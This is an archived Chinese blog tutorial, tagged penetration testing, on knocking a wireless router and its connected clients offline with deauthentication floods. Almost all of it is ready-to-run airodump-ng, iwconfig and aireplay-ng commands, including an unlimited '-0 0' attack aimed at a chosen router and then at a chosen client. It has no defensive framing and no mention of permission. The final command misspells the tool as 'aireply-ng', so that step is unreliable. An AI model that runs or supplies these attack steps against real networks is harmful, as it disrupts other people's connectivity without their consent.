---
title: 对无线路由发起DoS攻击
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/01/26/%E5%AF%B9%E6%97%A0%E7%BA%BF%E8%B7%AF%E7%94%B1%E5%8F%91%E8%B5%B7DoS%E6%94%BB%E5%87%BB
published_at: '2024-01-26'
archived_at: '2026-12-29'
category: 13-network-system
tags:
- 渗透测试
summary: 对无线路由发起DoS攻击先断开连接，查看附近所有WiFi： 1airodump-ng wlan0 记录目标MAC地址，尝试攻击，“-0 0”表示无限次数攻击： 1aireplay-ng -0 0 -a MAC地址 wlan0
  很有可能本机与目标路由不在同一信道，尝试更改信道： 1iwconfig wlan0 chann...
license: 版权归原作者所有
content_hash: sha256:147529bdaf358a97c6b7b4bd2d9a3a4ea1258ffcb4ebcbf34358595304805c4e
---

> **原文标题**：对无线路由发起DoS攻击
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/01/26/%E5%AF%B9%E6%97%A0%E7%BA%BF%E8%B7%AF%E7%94%B1%E5%8F%91%E8%B5%B7DoS%E6%94%BB%E5%87%BB>
> **发布日期**：2024-01-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

先断开连接，查看附近所有WiFi：

```bash
airodump-ng wlan0
```

记录目标MAC地址，尝试攻击，“-0 0”表示无限次数攻击：

```bash
aireplay-ng -0 0 -a MAC地址 wlan0
```

很有可能本机与目标路由不在同一信道，尝试更改信道：

```bash
iwconfig wlan0 channel 目标信道
```

以上流程适用于攻击该无线路由，以下方法为针对目标终端。

查看都有哪些终端连接到该无线路由：

```bash
airodump-ng --bssid 无线路由MAC地址 wlan0
```

嗅探到目标终端的MAC地址后，再次确认是否在同一信道，尝试进行攻击：

```bash
aireply-ng -0 0 -a 无线路由MAC地址 -c 目标终端MAC地址 wlan0
```
